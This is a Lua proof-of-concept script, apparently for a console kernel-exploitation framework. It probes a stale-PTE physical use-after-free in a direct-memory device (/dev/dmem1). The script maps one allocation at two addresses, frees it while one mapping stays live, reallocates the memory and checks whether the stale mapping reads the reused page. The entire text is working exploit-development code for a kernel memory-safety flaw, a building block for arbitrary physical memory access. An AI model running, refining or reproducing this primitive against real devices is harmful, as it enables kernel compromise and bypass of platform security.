-- Decisive phys-UAF test, avoiding VA-recycling confound.
-- A,B = two DISTINCT VAs aliasing the same directMemStart P1. Write M1 via A, confirm B aliases.
-- release(P1) [do NOT unmap B]. realloc P2, map C, write M3 via C.
-- Read B (distinct from C): ==M3 => B's PTE still maps phys P1 now reused by P2 = STALE-PTE PHYS-UAF.
--                           ==M1 => B survived but phys not reclaimed into it; fault => torn down.
syscall.resolve({ getpid=20, open=5, close=6, ioctl=54, mmap=0x1dd, set_chicken_switches=0x283 })
local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errs() if get_error_string then return tostring(get_error_string()) end return "?" end
local function p(...) print(string.format(...)) end
local SIZE=0x4000
local BAD=num(uint64("0xffffffffffffffff"))
local fd
local function alloc() local a=memory.alloc(0x40); for i=0,7 do memory.write_qword(a+i*8,0) end
  memory.write_qword(a+0x10,SIZE); memory.write_qword(a+0x18,SIZE); memory.write_dword(a+0x20,1)
  return num(syscall.ioctl(fd,0xC0288011,a)), memory.read_qword(a) end
local function mapP(off) return uint64(syscall.mmap(0,SIZE,3,0x0E000001,fd,off)) end
local function release(off) local b=memory.alloc(0x10); memory.write_qword(b,off); memory.write_qword(b+8,SIZE)
  return num(syscall.ioctl(fd,0x80108002,b)) end
local function valid(a) return num(a)~=BAD and num(a)>0 end

function main()
  p("[U2] pid=%d", num(syscall.getpid()))
  num(syscall.set_chicken_switches(1))
  local pbuf=memory.alloc(0x20); memory.write_buffer(pbuf,"/dev/dmem1\0")
  fd=num(syscall.open(pbuf,2))
  local r,P1=alloc(); if r~=0 then p("[U2] alloc fail %s",errs()); return end
  local A=mapP(P1); local B=mapP(P1)
  p("[U2] P1=%s A=%s B=%s", hex(P1), hex(A), hex(B))
  if not (valid(A) and valid(B)) then p("[U2] map fail %s",errs()); return end
  local M1=uint64("0x00000000A11CE001"); memory.write_qword(A,M1)
  p("[U2] B aliases A: B=%s match=%s", hex(memory.read_qword(B)), tostring(num(memory.read_qword(B))==num(M1)))

  local rr=release(P1); p("[U2] release(P1) ret=%d", rr)

  local r2,P2=alloc(); local C=mapP(P2)
  p("[U2] P2=%s reuse=%s C=%s (C==B? %s)", hex(P2), tostring(num(P2)==num(P1)), hex(C), tostring(valid(C) and num(C)==num(B)))
  if valid(C) then memory.write_qword(C, uint64("0x00000000DEADBEEF")) end

  p("[U2] LAST read B (may fault if torn down)")
  local vb=memory.read_qword(B)
  p("[U2] B after release+realloc = %s", hex(vb))
  local uaf = (num(vb)==0xDEADBEEF) and valid(C) and num(C)~=num(B)
  p("[U2] VERDICT stale-PTE phys-UAF = %s  (B distinct from C and sees reused phys)", tostring(uaf))
end
main()
